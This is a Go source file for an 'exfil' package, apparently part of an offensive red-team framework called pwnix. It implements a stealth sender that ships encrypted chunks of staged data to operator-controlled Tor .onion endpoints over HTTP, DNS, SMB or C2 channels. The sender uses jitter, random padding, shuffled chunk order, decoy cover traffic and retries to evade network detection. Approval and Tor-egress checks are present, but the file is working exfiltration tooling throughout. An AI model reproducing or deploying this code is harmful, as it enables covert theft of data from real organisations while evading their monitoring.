package exfil

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/url"
	"regexp"
	"strings"
	"time"

	"pwnix/internal/tor"
)

var (
	ErrNotApproved        = errors.New("exfil: real transfer is not approved by campaign profile")
	ErrTransportStatus    = errors.New("exfil: transport rejected frame")
	ErrStealthProfile     = errors.New("exfil: invalid stealth profile")
	ErrDestinationUnknown = errors.New("exfil: unknown operator destination")
)

// EgressGuard enforces the Tor-only egress requirement. Every real transfer
// checks CheckTor before emitting any frame; nil/error fails closed.
type EgressGuard interface {
	CheckTor(ctx context.Context) error
}

// ApprovalFunc is the campaign-profile/auto-approval boundary for a real
// transfer. Nil fails closed.
type ApprovalFunc func(ctx context.Context, engagementID, destinationID string) error

// OperatorDestination is resolved only by ID from an operator DestinationProfile;
// callers never pass free-form URLs or hosts to transports.
type OperatorDestination struct {
	ID            string  `json:"id"`
	Channel       Channel `json:"channel"`
	Endpoint      string  `json:"endpoint,omitempty"`
	Path          string  `json:"path,omitempty"`
	SMBHost       string  `json:"smb_host,omitempty"`
	SMBShare      string  `json:"smb_share,omitempty"`
	CredentialRef string  `json:"credential_ref,omitempty"`
	C2SessionID   string  `json:"c2_session_id,omitempty"`
	MaxBytes      int64   `json:"max_bytes"`
}

var (
	operatorIDRE   = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9._:-]{0,127}$`)
	operatorHostRE = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9.-]{0,253}$`)
)

func validOperatorEndpoint(raw string) (string, bool) {
	raw = strings.TrimSpace(raw)
	if raw == "" || raw != strings.TrimSpace(raw) || len(raw) > 512 || strings.ContainsAny(raw, " \t\r\n") {
		return "", false
	}
	u, err := url.Parse(raw)
	if err != nil || u.Scheme != "https" || u.User != nil || u.Host == "" {
		return "", false
	}
	host := strings.ToLower(strings.TrimSuffix(u.Hostname(), "."))
	if !validOnionRealHost(host) {
		return "", false
	}
	return raw, true
}

func validOnionRealHost(host string) bool {
	return len(host) == 56+len(".onion") && strings.HasSuffix(host, ".onion")
}

func extractDNSOnionHost(raw string) (string, bool) {
	raw = strings.TrimSpace(raw)
	if raw == "" || len(raw) > 512 || strings.ContainsAny(raw, " \t\r\n") {
		return "", false
	}
	u, err := url.Parse(raw)
	if err != nil {
		return "", false
	}
	if u.Scheme != "dns" && u.Scheme != "https" {
		return "", false
	}
	host := strings.ToLower(strings.TrimSuffix(u.Hostname(), "."))
	if !validOnionRealHost(host) {
		return "", false
	}
	return host, true
}

func (d OperatorDestination) Validate() error {
	if !operatorIDRE.MatchString(d.ID) {
		return fmt.Errorf("%w: destination id invalid", ErrDestinationUnknown)
	}
	if !d.Channel.Valid() {
		return fmt.Errorf("%w: destination channel invalid", ErrDestinationUnknown)
	}
	if d.MaxBytes <= 0 || d.MaxBytes > MaxRealTotalBytes {
		return fmt.Errorf("%w: destination max_bytes out of range", ErrDestinationUnknown)
	}
	if d.Path != "" && (len(d.Path) > 512 || strings.ContainsAny(d.Path, "\x00\r\n") || strings.Contains(d.Path, "..")) {
		return fmt.Errorf("%w: destination path invalid", ErrDestinationUnknown)
	}
	switch d.Channel {
	case ChannelHTTP:
		if _, ok := validOperatorEndpoint(d.Endpoint); !ok {
			return fmt.Errorf("%w: http destination must be an https .onion endpoint", ErrDestinationUnknown)
		}
	case ChannelDNS:
		if _, ok := extractDNSOnionHost(d.Endpoint); !ok {
			return fmt.Errorf("%w: dns destination must be a dns://<onion> or https://<onion> host", ErrDestinationUnknown)
		}
	case ChannelSMB:
		host := strings.ToLower(strings.TrimSuffix(strings.TrimSpace(d.SMBHost), "."))
		if host == "" || !operatorHostRE.MatchString(host) || validOnionRealHost(host) || strings.ContainsAny(host, "/\\") {
			return fmt.Errorf("%w: smb destination requires an assigned host", ErrDestinationUnknown)
		}
		if d.SMBShare == "" || len(d.SMBShare) > 128 || strings.ContainsAny(d.SMBShare, "/\\\x00\r\n") || strings.Contains(d.SMBShare, "..") {
			return fmt.Errorf("%w: smb destination share invalid", ErrDestinationUnknown)
		}
		if !operatorIDRE.MatchString(d.CredentialRef) {
			return fmt.Errorf("%w: smb destination requires credential_ref", ErrDestinationUnknown)
		}
		if d.Endpoint != "" {
			if _, ok := validOperatorEndpoint(d.Endpoint); !ok {
				return fmt.Errorf("%w: smb endpoint must be https .onion if set", ErrDestinationUnknown)
			}
		}
	case ChannelC2:
		if _, ok := validOperatorEndpoint(d.Endpoint); !ok {
			return fmt.Errorf("%w: c2 destination must be an https .onion endpoint", ErrDestinationUnknown)
		}
		if !operatorIDRE.MatchString(d.C2SessionID) {
			return fmt.Errorf("%w: c2 destination requires c2_session_id", ErrDestinationUnknown)
		}
	}
	return nil
}

// DestinationProfile is the operator-controlled destination allowlist.
type DestinationProfile struct {
	byID map[string]OperatorDestination
}

func NewDestinationProfile(dests ...OperatorDestination) (*DestinationProfile, error) {
	if len(dests) == 0 || len(dests) > 256 {
		return nil, fmt.Errorf("%w: operator destination profile must have 1..256 entries", ErrDestinationUnknown)
	}
	byID := map[string]OperatorDestination{}
	for _, d := range dests {
		if err := d.Validate(); err != nil {
			return nil, err
		}
		if _, dup := byID[d.ID]; dup {
			return nil, fmt.Errorf("%w: duplicate destination %q", ErrDestinationUnknown, d.ID)
		}
		byID[d.ID] = d
	}
	return &DestinationProfile{byID: byID}, nil
}

func (p *DestinationProfile) Resolve(id string) (OperatorDestination, error) {
	if p == nil {
		return OperatorDestination{}, ErrDestinationUnknown
	}
	d, ok := p.byID[strings.TrimSpace(id)]
	if !ok {
		return OperatorDestination{}, fmt.Errorf("%w: %q", ErrDestinationUnknown, id)
	}
	return d, nil
}

// StealthProfile bounds pacing, padding, ordering, retry and overall caps for
// one real-exfiltration transfer. Defaults are safe; all knobs are bounded.
type StealthProfile struct {
	PerChunkDelayMS  int         `json:"per_chunk_delay_ms"`
	JitterMinMS      int         `json:"jitter_min_ms"`
	JitterMaxMS      int         `json:"jitter_max_ms"`
	ChunkSizeMin     int         `json:"chunk_size_min"`
	ChunkSizeMax     int         `json:"chunk_size_max"`
	PaddingBytesMin  int         `json:"padding_bytes_min"`
	PaddingBytesMax  int         `json:"padding_bytes_max"`
	ChunkOrder       string      `json:"chunk_order"` // ordered|randomized
	Concurrency      int         `json:"concurrency"`
	CoverTraffic     bool        `json:"cover_traffic"`
	ReuseConnections bool        `json:"reuse_connections"`
	BackoffAttempts  int         `json:"backoff_attempts"`
	BackoffBaseMS    int         `json:"backoff_base_ms"`
	BackoffMaxMS     int         `json:"backoff_max_ms"`
	MaxTotalBytes    int64       `json:"max_total_bytes"`
	MaxChunks        int         `json:"max_chunks"`
	HTTP             HTTPProfile `json:"http"`
}

func DefaultStealthProfile() StealthProfile {
	p := StealthProfile{
		ChunkOrder: "ordered", Concurrency: 1, BackoffAttempts: 1,
		BackoffBaseMS: 250, BackoffMaxMS: 5000, MaxTotalBytes: MaxRealTotalBytes,
		MaxChunks: MaxRealChunks, HTTP: DefaultHTTPProfile(),
	}
	return p
}

func (p *StealthProfile) normalize() {
	if p.ChunkOrder == "" {
		p.ChunkOrder = "ordered"
	}
	if p.Concurrency == 0 {
		p.Concurrency = 1
	}
	if p.BackoffAttempts == 0 {
		p.BackoffAttempts = 1
	}
	if p.BackoffBaseMS == 0 {
		p.BackoffBaseMS = 250
	}
	if p.BackoffMaxMS == 0 {
		p.BackoffMaxMS = 5000
	}
	if p.MaxTotalBytes == 0 {
		p.MaxTotalBytes = MaxRealTotalBytes
	}
	if p.MaxChunks == 0 {
		p.MaxChunks = MaxRealChunks
	}
	if p.HTTP.UserAgent == "" {
		p.HTTP = DefaultHTTPProfile()
	}
}

func (p StealthProfile) Validate() error {
	if p.PerChunkDelayMS < 0 || p.PerChunkDelayMS > 60000 {
		return ErrStealthProfile
	}
	if p.JitterMinMS < 0 || p.JitterMaxMS < p.JitterMinMS || p.JitterMaxMS > 60000 {
		return ErrStealthProfile
	}
	if p.ChunkSizeMin != 0 || p.ChunkSizeMax != 0 {
		if p.ChunkSizeMin < 64 || p.ChunkSizeMax > MaxChunkBytesReal || p.ChunkSizeMax < p.ChunkSizeMin {
			return ErrStealthProfile
		}
	}
	if p.PaddingBytesMin < 0 || p.PaddingBytesMax < p.PaddingBytesMin || p.PaddingBytesMax > 4096 {
		return ErrStealthProfile
	}
	if p.ChunkOrder != "ordered" && p.ChunkOrder != "randomized" {
		return ErrStealthProfile
	}
	if p.Concurrency < 1 || p.Concurrency > 8 {
		return ErrStealthProfile
	}
	if p.BackoffAttempts < 1 || p.BackoffAttempts > 8 {
		return ErrStealthProfile
	}
	if p.BackoffBaseMS < 10 || p.BackoffBaseMS > 60000 || p.BackoffMaxMS < p.BackoffBaseMS || p.BackoffMaxMS > 300000 {
		return ErrStealthProfile
	}
	if p.MaxTotalBytes < 1 || p.MaxTotalBytes > MaxRealTotalBytes || p.MaxChunks < 1 || p.MaxChunks > MaxRealChunks {
		return ErrStealthProfile
	}
	if err := p.HTTP.Validate(); err != nil {
		return fmt.Errorf("%w: %v", ErrStealthProfile, err)
	}
	return nil
}

// TransferFrame is the bounded opaque wire frame emitted by transports. It
// carries only encrypted chunk bytes plus padding/decoy metadata.
type TransferFrame struct {
	Version    int    `json:"version"`
	JobID      string `json:"job_id"`
	ChunkIndex int    `json:"chunk_index"`
	Payload    []byte `json:"payload"`
	Padding    []byte `json:"padding,omitempty"`
	Decoy      bool   `json:"decoy,omitempty"`
}

const maxTransferFrameBytes = 1 << 20

func EncodeTransferFrame(frame TransferFrame) ([]byte, error) {
	if frame.Version != 1 || frame.JobID == "" || len(frame.JobID) > 128 || frame.ChunkIndex < 0 || (!frame.Decoy && len(frame.Payload) == 0) || len(frame.Payload) > MaxChunkBytesReal*2 {
		return nil, ErrExfilTamper
	}
	if len(frame.Padding) > 4096 {
		return nil, ErrStealthProfile
	}
	raw, err := json.Marshal(frame)
	if err != nil {
		return nil, err
	}
	if len(raw) > maxTransferFrameBytes {
		return nil, ErrExfilSize
	}
	return raw, nil
}

func DecodeTransferFrame(raw []byte) (TransferFrame, error) {
	var f TransferFrame
	if len(raw) == 0 || len(raw) > maxTransferFrameBytes {
		return f, ErrExfilTamper
	}
	dec := json.NewDecoder(strings.NewReader(string(raw)))
	dec.DisallowUnknownFields()
	if err := dec.Decode(&f); err != nil {
		return f, fmt.Errorf("%w: frame decode", ErrExfilTamper)
	}
	var extra any
	if err := dec.Decode(&extra); !errors.Is(err, io.EOF) {
		return f, fmt.Errorf("%w: trailing frame data", ErrExfilTamper)
	}
	if f.Version != 1 || f.JobID == "" || f.ChunkIndex < 0 || (!f.Decoy && len(f.Payload) == 0) || len(f.Padding) > 4096 {
		return f, ErrExfilTamper
	}
	return f, nil
}

// RealTransferMetrics is the strict JSON metric contract for real transfers.
// No plaintext or secret values are present.
type RealTransferMetrics struct {
	Channel       string `json:"channel"`
	DestinationID string `json:"destination_id"`
	BytesSent     int64  `json:"bytes_sent"`
	Chunks        int    `json:"chunks"`
	Status        string `json:"status"`
	Marker        string `json:"marker,omitempty"`
}

func (m RealTransferMetrics) Validate() error {
	if !Channel(m.Channel).Valid() || !operatorIDRE.MatchString(m.DestinationID) {
		return errors.New("exfil: invalid real transfer metric identity")
	}
	if m.BytesSent < 0 || m.BytesSent > MaxRealTotalBytes*2 || m.Chunks < 0 || m.Chunks > MaxRealChunks {
		return errors.New("exfil: real transfer metric bounds invalid")
	}
	switch m.Status {
	case "ok", "partial", "failed":
	default:
		return errors.New("exfil: invalid real transfer metric status")
	}
	if m.Marker != "" && (len(m.Marker) > 128 || strings.ContainsAny(m.Marker, "\x00\r\n") || strings.Contains(strings.ToLower(m.Marker), "secret")) {
		return errors.New("exfil: invalid real transfer metric marker")
	}
	return nil
}

func ParseRealTransferMetrics(raw []byte) (RealTransferMetrics, error) {
	var m RealTransferMetrics
	if len(raw) == 0 || len(raw) > 8<<10 {
		return m, errors.New("exfil: metrics empty or exceeds bound")
	}
	dec := json.NewDecoder(strings.NewReader(string(raw)))
	dec.DisallowUnknownFields()
	if err := dec.Decode(&m); err != nil {
		return m, err
	}
	var extra any
	if err := dec.Decode(&extra); !errors.Is(err, io.EOF) {
		return m, errors.New("exfil: metrics trailing data")
	}
	if err := m.Validate(); err != nil {
		return m, err
	}
	return m, nil
}

type TransferRequest struct {
	Manifest       StagedManifest
	Chunks         []StagedChunk // must include Encrypted bytes matching manifest descriptors
	Stealth        StealthProfile
	PriorCompleted []int
	Approval       ApprovalFunc
	Marker         string
	Rng            func() float64
	Sleep          func(ctx context.Context, d time.Duration) error
	Logf           func(string)
}

type TransferOutcome struct {
	Metrics         RealTransferMetrics
	CompletedChunks []int
	FailedChunk     int
	Error           string
}

// TransportSet wires fake/real channel adapters. Production adapters route
// through Tor-only egress; tests inject in-process fake listeners.
type TransportSet struct {
	HTTP *HTTPTransport
	DNS  *DNSTransport
	SMB  *SMBTransport
	C2   *C2Transport
}

type StealthSender struct {
	Guard        EgressGuard
	Destinations *DestinationProfile
	Transports   TransportSet
	Now          func() time.Time
}

func NewStealthSender(guard EgressGuard, dests *DestinationProfile, transports TransportSet) (*StealthSender, error) {
	if guard == nil || dests == nil {
		return nil, errors.New("exfil: stealth sender guard and destinations are required")
	}
	return &StealthSender{Guard: guard, Destinations: dests, Transports: transports, Now: func() time.Time { return time.Now().UTC() }}, nil
}

func checkEgressGuard(ctx context.Context, guard EgressGuard) error {
	if guard == nil {
		return tor.ErrTorUnavailable
	}
	if ctx == nil {
		ctx = context.Background()
	}
	if err := guard.CheckTor(ctx); err != nil {
		if errors.Is(err, tor.ErrTorUnavailable) {
			return err
		}
		return fmt.Errorf("%w: %v", tor.ErrTorUnavailable, err)
	}
	return nil
}

func clampRng(v float64) float64 {
	if v < 0 || v != v {
		return 0
	}
	if v >= 1 {
		return 0.999999
	}
	return v
}

func paddingFor(profile StealthProfile, rng func() float64) []byte {
	if profile.PaddingBytesMax <= 0 {
		return nil
	}
	lo := profile.PaddingBytesMin
	hi := profile.PaddingBytesMax
	n := lo
	if hi > lo {
		n = lo + int(clampRng(rng())*float64(hi-lo+1))
		if n > hi {
			n = hi
		}
	}
	if n <= 0 {
		return nil
	}
	out := make([]byte, n)
	sum := sha256.Sum256([]byte(fmt.Sprintf("padding-%d-%d", n, int(clampRng(rng())*1e6))))
	for i := range out {
		out[i] = sum[i%len(sum)]
	}
	return out
}

func pacedDelay(profile StealthProfile, rng func() float64) time.Duration {
	ms := profile.PerChunkDelayMS
	if profile.JitterMaxMS > profile.JitterMinMS {
		ms += profile.JitterMinMS + int(clampRng(rng())*float64(profile.JitterMaxMS-profile.JitterMinMS+1))
		if ms > profile.PerChunkDelayMS+profile.JitterMaxMS {
			ms = profile.PerChunkDelayMS + profile.JitterMaxMS
		}
	} else {
		ms += profile.JitterMinMS
	}
	if ms <= 0 {
		return 0
	}
	return time.Duration(ms) * time.Millisecond
}

func backoffDelay(profile StealthProfile, attempt int) time.Duration {
	ms := profile.BackoffBaseMS
	for i := 0; i < attempt; i++ {
		ms *= 2
		if ms > profile.BackoffMaxMS {
			ms = profile.BackoffMaxMS
			break
		}
	}
	if ms > profile.BackoffMaxMS {
		ms = profile.BackoffMaxMS
	}
	return time.Duration(ms) * time.Millisecond
}

func chunkOrder(chunks []StagedChunk, profile StealthProfile, rng func() float64) []int {
	order := make([]int, len(chunks))
	for i := range order {
		order[i] = i
	}
	if profile.ChunkOrder == "randomized" {
		for i := len(order) - 1; i > 0; i-- {
			j := int(clampRng(rng()) * float64(i+1))
			if j > i {
				j = i
			}
			order[i], order[j] = order[j], order[i]
		}
	}
	return order
}

func verifyTransferChunks(manifest StagedManifest, chunks []StagedChunk) error {
	if len(chunks) != manifest.ChunkCount || len(chunks) != len(manifest.Chunks) {
		return ErrExfilTamper
	}
	for i := range chunks {
		c := chunks[i]
		mc := manifest.Chunks[i]
		if c.Path != mc.Path || c.Offset != mc.Offset || c.Length != mc.Length ||
			c.SHA256 != mc.SHA256 || c.EncryptedSHA256 != mc.EncryptedSHA256 || c.KeyID != mc.KeyID {
			return fmt.Errorf("%w: chunk %d descriptor differs from manifest", ErrExfilTamper, i)
		}
		if len(c.Encrypted) == 0 {
			return fmt.Errorf("%w: chunk %d missing ciphertext", ErrExfilTamper, i)
		}
		sum := sha256.Sum256(c.Encrypted)
		if !stringsEqualHex(hex.EncodeToString(sum[:]), mc.EncryptedSHA256) {
			return fmt.Errorf("%w: chunk %d ciphertext hash mismatch", ErrExfilTamper, i)
		}
	}
	return nil
}

// Send transmits a staged encrypted job through the destination's channel with
// bounded pacing/padding/ordering/retry, preserving resumability on failure.
func (s *StealthSender) Send(ctx context.Context, req TransferRequest) (TransferOutcome, error) {
	if s == nil {
		return TransferOutcome{}, errors.New("exfil: stealth sender is not configured")
	}
	if ctx == nil {
		ctx = context.Background()
	}
	profile := req.Stealth
	profile.normalize()
	if err := profile.Validate(); err != nil {
		return TransferOutcome{}, err
	}
	if err := req.Manifest.Validate(); err != nil {
		return TransferOutcome{}, err
	}
	if err := verifyTransferChunks(req.Manifest, req.Chunks); err != nil {
		return TransferOutcome{}, err
	}
	dest, err := s.Destinations.Resolve(req.Manifest.DestinationID)
	if err != nil {
		return TransferOutcome{}, err
	}
	if req.Manifest.TotalBytes > dest.MaxBytes || req.Manifest.TotalBytes > profile.MaxTotalBytes {
		return TransferOutcome{}, ErrExfilSize
	}
	if req.Manifest.ChunkCount > profile.MaxChunks {
		return TransferOutcome{}, ErrExfilSize
	}
	if req.Manifest.ChunkSize > 0 && profile.ChunkSizeMax > 0 && req.Manifest.ChunkSize > profile.ChunkSizeMax {
		return TransferOutcome{}, ErrStealthProfile
	}
	if req.Approval == nil {
		return TransferOutcome{}, ErrNotApproved
	}
	if err := req.Approval(ctx, req.Manifest.EngagementID, req.Manifest.DestinationID); err != nil {
		return TransferOutcome{}, fmt.Errorf("%w: %v", ErrNotApproved, err)
	}
	if err := checkEgressGuard(ctx, s.Guard); err != nil {
		return TransferOutcome{}, err
	}
	rng := req.Rng
	if rng == nil {
		rng = func() float64 { return 0.5 }
	}
	sleep := req.Sleep
	if sleep == nil {
		sleep = func(ctx context.Context, d time.Duration) error {
			if d <= 0 {
				return nil
			}
			t := time.NewTimer(d)
			defer t.Stop()
			select {
			case <-ctx.Done():
				return ctx.Err()
			case <-t.C:
				return nil
			}
		}
	}
	logf := req.Logf
	if logf == nil {
		logf = func(string) {}
	}
	done := map[int]bool{}
	for _, idx := range req.PriorCompleted {
		if idx < 0 || idx >= len(req.Chunks) {
			return TransferOutcome{}, ErrExfilTamper
		}
		done[idx] = true
	}
	outcome := TransferOutcome{Metrics: RealTransferMetrics{Channel: string(dest.Channel), DestinationID: dest.ID, Status: "failed", Marker: req.Marker}}
	// One bounded decoy/cover frame when enabled; never contains real data.
	if profile.CoverTraffic {
		decoy := TransferFrame{Version: 1, JobID: req.Manifest.JobID, ChunkIndex: 0, Decoy: true, Padding: paddingFor(profile, rng)}
		rawDecoy, derr := EncodeTransferFrame(decoy)
		if derr != nil {
			return outcome, derr
		}
		if derr := s.sendOne(ctx, dest, profile, req.Manifest.JobID, 0, rawDecoy); derr != nil {
			outcome.Metrics.Status = "failed"
			outcome.Error = derr.Error()
			return outcome, derr
		}
		outcome.Metrics.BytesSent += int64(len(rawDecoy))
		logf(fmt.Sprintf("exfil decoy sent dest=%s", dest.ID))
	}
	sentThisCall := 0
	firstAttempt := true
	for _, idx := range chunkOrder(req.Chunks, profile, rng) {
		if done[idx] {
			continue
		}
		if err := ctx.Err(); err != nil {
			outcome.Metrics.Status = "partial"
			outcome.Error = err.Error()
			return outcome, err
		}
		if !firstAttempt {
			if d := pacedDelay(profile, rng); d > 0 {
				if err := sleep(ctx, d); err != nil {
					outcome.Metrics.Status = "partial"
					outcome.Error = err.Error()
					return outcome, err
				}
			}
		}
		firstAttempt = false
		frame := TransferFrame{
			Version: 1, JobID: req.Manifest.JobID, ChunkIndex: idx,
			Payload: req.Chunks[idx].Encrypted, Padding: paddingFor(profile, rng),
		}
		rawFrame, ferr := EncodeTransferFrame(frame)
		if ferr != nil {
			return outcome, ferr
		}
		var sendErr error
		for attempt := 0; attempt < profile.BackoffAttempts; attempt++ {
			if attempt > 0 {
				if serr := sleep(ctx, backoffDelay(profile, attempt-1)); serr != nil {
					sendErr = serr
					break
				}
			}
			sendErr = s.sendOne(ctx, dest, profile, req.Manifest.JobID, idx, rawFrame)
			if sendErr == nil {
				break
			}
			logf(fmt.Sprintf("exfil chunk attempt failed dest=%s chunk=%d attempt=%d", dest.ID, idx, attempt+1))
		}
		if sendErr != nil {
			outcome.Metrics.Status = "partial"
			outcome.Metrics.Chunks = sentThisCall
			outcome.FailedChunk = idx
			outcome.Error = sendErr.Error()
			outcome.CompletedChunks = completedList(done)
			return outcome, sendErr
		}
		done[idx] = true
		sentThisCall++
		outcome.Metrics.BytesSent += int64(len(rawFrame))
		outcome.Metrics.Chunks = sentThisCall
		logf(fmt.Sprintf("exfil chunk sent dest=%s chunk=%d bytes=%d", dest.ID, idx, len(rawFrame)))
	}
	outcome.Metrics.Status = "ok"
	outcome.Metrics.Chunks = sentThisCall
	outcome.CompletedChunks = completedList(done)
	return outcome, nil
}

func completedList(done map[int]bool) []int {
	out := make([]int, 0, len(done))
	for idx, ok := range done {
		if ok {
			out = append(out, idx)
		}
	}
	for i := 0; i < len(out); i++ {
		for j := i + 1; j < len(out); j++ {
			if out[j] < out[i] {
				out[i], out[j] = out[j], out[i]
			}
		}
	}
	return out
}

func (s *StealthSender) sendOne(ctx context.Context, dest OperatorDestination, profile StealthProfile, jobID string, chunkIndex int, frame []byte) error {
	switch dest.Channel {
	case ChannelHTTP:
		if s.Transports.HTTP == nil {
			return errors.New("exfil: HTTP transport is not configured")
		}
		return s.Transports.HTTP.Send(ctx, dest, jobID, chunkIndex, frame, profile.ReuseConnections)
	case ChannelDNS:
		if s.Transports.DNS == nil {
			return errors.New("exfil: DNS transport is not configured")
		}
		return s.Transports.DNS.Send(ctx, dest, jobID, chunkIndex, frame)
	case ChannelSMB:
		if s.Transports.SMB == nil {
			return errors.New("exfil: SMB transport is not configured")
		}
		return s.Transports.SMB.Send(ctx, dest, jobID, chunkIndex, frame)
	case ChannelC2:
		if s.Transports.C2 == nil {
			return errors.New("exfil: C2 transport is not configured")
		}
		return s.Transports.C2.Send(ctx, dest, jobID, chunkIndex, frame)
	default:
		return ErrUnknownDestination
	}
}
